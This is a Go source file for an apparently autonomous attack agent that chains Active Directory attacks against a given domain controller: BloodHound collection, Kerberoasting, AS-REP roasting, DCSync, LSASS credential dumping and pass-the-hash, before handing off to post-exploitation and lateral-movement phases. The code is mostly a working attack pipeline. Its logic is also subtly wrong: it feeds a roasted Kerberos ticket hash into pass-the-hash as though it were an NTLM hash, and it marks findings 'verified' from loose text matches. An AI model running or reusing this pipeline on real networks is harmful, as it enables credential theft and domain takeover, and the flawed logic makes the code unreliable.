package agents

import (
	"context"
	"fmt"
	"strings"
	"time"

	"github.com/0xP4X/drogonclaw-go/internal/agent/multiorch"
	"github.com/0xP4X/drogonclaw-go/internal/memory"
)

type ADAgent struct {
	cfg multiorch.AgentConfig
	col *nodeCollector
	fb  *findingBuilder
}

func NewADAgent(cfg multiorch.AgentConfig) multiorch.Agent {
	return &ADAgent{cfg: cfg}
}

func (a *ADAgent) Name() string          { return "ad" }
func (a *ADAgent) CanHandle(p string) bool { return p == "ad" }

func (a *ADAgent) Execute(ctx context.Context, input multiorch.AgentInput, emit multiorch.EmitFunc) (multiorch.AgentOutput, error) {
	start := time.Now()
	a.col = &nodeCollector{}
	a.fb = newFindingBuilder()

	target := input.Target
	if target == "" {
		return multiorch.AgentOutput{Duration: time.Since(start), Errors: []error{fmt.Errorf("ad: target (domain) is required")}}, nil
	}
	dcIP := a.resolveDCIP(input)
	if dcIP == "" {
		return multiorch.AgentOutput{Duration: time.Since(start), Errors: []error{fmt.Errorf("ad: dc_ip is required (set Credentials[dc_ip] or Context[dc_ip])")}}, nil
	}
	user := credentialValue(input, a.cfg, "username")
	if user == "" {
		user = credentialValue(input, a.cfg, "user")
	}
	password := credentialValue(input, a.cfg, "password")
	hash := credentialValue(input, a.cfg, "hash")
	if hash == "" {
		hash = credentialValue(input, a.cfg, "ntlm_hash")
	}
	if user == "" || (password == "" && hash == "") {
		return multiorch.AgentOutput{Duration: time.Since(start), Errors: []error{fmt.Errorf("ad: credentials (username plus password or hash) are required")}}, nil
	}

	callEmit(emit, multiorch.Event{Type: "agent_start", Agent: "ad", Phase: "ad", Content: "Starting Active Directory attack phase"})

	tasks := a.adTasks(target, dcIP, user, password, hash)
	results := runTasks(ctx, a.cfg, tasks, emit)

	roastedHashes := a.collectRoastHashes(results)

	for id, r := range results {
		if isErrorOutput(r.Output) {
			continue
		}
		for _, f := range findingFromOutput(r.Tool, target, r.Output) {
			a.fb.add(f)
		}
		a.recordADNodes(id, target, dcIP, r.Output)
	}

	credentialTasks := a.credentialTasks(target, dcIP, user, password, hash, roastedHashes)
	if len(credentialTasks) > 0 {
		credResults := runTasks(ctx, a.cfg, credentialTasks, emit)
		for id, r := range credResults {
			if isErrorOutput(r.Output) {
				continue
			}
			for _, f := range findingFromOutput(r.Tool, target, r.Output) {
				a.fb.add(f)
			}
			a.recordCredentialNodes(id, target, dcIP, r.Output)
		}
	}

	a.col.addNode("target:"+target, memory.LabelTarget, map[string]any{"domain": target, "dc_ip": dcIP})

	callEmit(emit, multiorch.Event{
		Type:    "agent_done",
		Agent:   "ad",
		Phase:   "ad",
		Content: "AD attack phase complete",
		Data:    map[string]any{"findings": len(a.fb.list()), "roastable_hashes": len(roastedHashes)},
	})

	return multiorch.AgentOutput{
		Findings:   a.fb.list(),
		GraphDelta: a.col.delta(),
		NextPhases: []string{"postexploit", "lateral"},
		Duration:   time.Since(start),
	}, nil
}

func (a *ADAgent) resolveDCIP(input multiorch.AgentInput) string {
	if v := credentialValue(input, a.cfg, "dc_ip"); v != "" {
		return v
	}
	if input.Context != nil {
		if v, ok := input.Context["dc_ip"].(string); ok {
			return strings.TrimSpace(v)
		}
	}
	if input.Credentials != nil {
		if v := strings.TrimSpace(input.Credentials["dc_ip"]); v != "" {
			return v
		}
	}
	return ""
}

// adTasks builds the ordered AD attack path: collection first, then the
// independent roasting techniques in parallel, then domain-dump tools that
// require the collection phase to have succeeded.
func (a *ADAgent) adTasks(domain, dcIP, user, password, hash string) []toolTask {
	var tasks []toolTask

	tasks = append(tasks, toolTask{
		ID:   "bloodhound_collect",
		Tool: "ad_bloodhound_collect",
		Args: a.bloodhoundArgs(domain, dcIP, user, password, hash),
	})
	tasks = append(tasks, toolTask{
		ID:   "kerberoast",
		Tool: "run_ad_template",
		Args: map[string]any{"template": "ad_kerberoast", "params": map[string]any{"dc_ip": dcIP, "domain": domain, "user": user, "password": password}},
	})
	tasks = append(tasks, toolTask{
		ID:   "asreproast",
		Tool: "run_ad_template",
		Args: map[string]any{"template": "ad_asreproast", "params": map[string]any{"dc_ip": dcIP, "domain": domain}},
	})
	tasks = append(tasks, toolTask{
		ID:        "dcsync",
		Tool:      "run_ad_template",
		Args:      map[string]any{"template": "ad_dcsync", "params": map[string]any{"dc_ip": dcIP, "domain": domain, "user": user, "password": password}},
		DependsOn: []string{"bloodhound_collect"},
	})

	return tasks
}

func (a *ADAgent) bloodhoundArgs(domain, dcIP, user, password, hash string) map[string]any {
	args := map[string]any{
		"domain":   domain,
		"dc_ip":    dcIP,
		"username": user,
	}
	if password != "" {
		args["password"] = password
	}
	if hash != "" {
		args["hash"] = hash
	}
	return args
}

func (a *ADAgent) recordADNodes(taskID, domain, dcIP, output string) {
	low := strings.ToLower(output)
	switch taskID {
	case "bloodhound_collect":
		a.col.addNode("ad:domain:"+domain, memory.LabelTarget, map[string]any{"domain": domain, "dc_ip": dcIP})
		a.col.addNode("ad:collected:"+domain, memory.LabelService, map[string]any{"collector": "bloodhound", "domain": domain})
		a.col.addEdge("ad:domain:"+domain, "ad:collected:"+domain, "BLOODHOUND_COLLECTED")
	case "kerberoast":
		if strings.Contains(low, "$krb5tgs") || strings.Contains(low, "serviceprincipalname") || strings.Contains(low, "spn") {
			for _, line := range strings.Split(output, "\n") {
				if strings.HasPrefix(strings.TrimSpace(line), "$krb5tgs") {
					a.col.addNode("cred:kerberoast:"+domain, memory.LabelCredential, map[string]any{
						"type":   "kerberoastable_spn",
						"domain": domain,
					})
					a.fb.add(multiorch.Finding{
						ID:          "ad:kerberoast:" + domain,
						Type:        "credential",
						Severity:    "high",
						Title:       "Kerberoastable service account(s) discovered",
						Description: "TGS tickets captured for cracking",
						Target:      domain,
						Evidence:    []string{truncate(line, 200)},
						Verified:    true,
					})
					break
				}
			}
		}
	case "asreproast":
		if strings.Contains(low, "$krb5asrep") {
			a.col.addNode("cred:asrep:"+domain, memory.LabelCredential, map[string]any{
				"type":   "asrep_roastable",
				"domain": domain,
			})
			a.fb.add(multiorch.Finding{
				ID:          "ad:asrep:" + domain,
				Type:        "credential",
				Severity:    "high",
				Title:       "AS-REP roastable account(s) discovered",
				Description: "Accounts without Kerberos pre-authentication captured",
				Target:      domain,
				Evidence:    []string{truncate(output, 200)},
				Verified:    true,
			})
		}
	case "dcsync":
		if strings.Contains(low, "dumping") || strings.Contains(low, "hashes from") || strings.Contains(low, "ntds") || strings.Contains(low, "krbtgt") {
			a.col.addNode("cred:dcsync:"+domain, memory.LabelCredential, map[string]any{
				"type":   "dcsync_hashes",
				"domain": domain,
				"dc_ip":  dcIP,
			})
			a.col.addEdge("ad:domain:"+domain, "cred:dcsync:"+domain, "DCSYNC_DUMPS")
			a.fb.add(multiorch.Finding{
				ID:          "ad:dcsync:" + domain,
				Type:        "credential",
				Severity:    "critical",
				Title:       "DCSync succeeded — domain hashes dumped",
				Description: "NTDS.DIT extracted via replication rights",
				Target:      domain,
				Evidence:    []string{truncate(output, 300)},
				Verified:    true,
			})
		}
	}
}

// collectRoastHashes extracts hashcat-format TGS/AS-REP hashes from roast
// output so they can be passed to the cracking stage.
func (a *ADAgent) collectRoastHashes(results map[string]multiorch.SubagentResult) []string {
	var hashes []string
	for _, r := range results {
		for _, line := range strings.Split(r.Output, "\n") {
			line = strings.TrimSpace(line)
			if strings.HasPrefix(line, "$krb5tgs$") || strings.HasPrefix(line, "$krb5asrep$") {
				hashes = append(hashes, line)
			}
		}
	}
	return hashes
}

func (a *ADAgent) credentialTasks(domain, dcIP, user, password, hash string, roastHashes []string) []toolTask {
	var tasks []toolTask

	args := map[string]any{"target": dcIP, "user": user}
	if password != "" {
		args["password"] = password
	}
	if hash != "" {
		args["ntlm_hash"] = hash
	}
	tasks = append(tasks, toolTask{
		ID:   "dump_lsass",
		Tool: "ad_dump_lsass",
		Args: args,
	})

	if len(roastHashes) > 0 {
		tasks = append(tasks, toolTask{
			ID:   "pass_the_hash",
			Tool: "ad_pass_the_hash",
			Args: map[string]any{
				"target_ip": dcIP,
				"user":      user,
				"hash":      roastHashes[0],
				"command":   "whoami",
			},
		})
	}
	return tasks
}

func (a *ADAgent) recordCredentialNodes(taskID, domain, dcIP, output string) {
	low := strings.ToLower(output)
	switch taskID {
	case "dump_lsass":
		if strings.Contains(low, "ntlm") || strings.Contains(low, "hash") || strings.Contains(low, "cached") {
			a.col.addNode("cred:lsass:"+domain, memory.LabelCredential, map[string]any{
				"type":   "lsass_hashes",
				"target": domain,
			})
			a.col.addEdge("asset:"+dcIP, "cred:lsass:"+domain, "HAS_LM_NT_HASHES")
			a.fb.add(multiorch.Finding{
				ID:          "ad:lsass:" + domain,
				Type:        "credential",
				Severity:    "critical",
				Title:       "LSASS dump yielded NT hashes",
				Description: "NTLM and/or cached credentials extracted",
				Target:      domain,
				Evidence:    []string{truncate(output, 300)},
				Verified:    true,
			})
		}
	case "pass_the_hash":
		if !isErrorOutput(output) && (strings.Contains(low, "nt authority") || strings.Contains(low, "administrator") || strings.Contains(low, "corp\\")) {
			a.col.addNode("cred:pth:"+domain, memory.LabelCredential, map[string]any{
				"type":   "pass_the_hash_lateral",
				"target": domain,
			})
			a.fb.add(multiorch.Finding{
				ID:          "ad:pth:" + domain,
				Type:        "credential",
				Severity:    "high",
				Title:       "Pass-the-hash lateral movement succeeded",
				Description: "NTLM hash reused for remote command execution",
				Target:      domain,
				Evidence:    []string{truncate(output, 300)},
				Verified:    true,
			})
		}
	}
}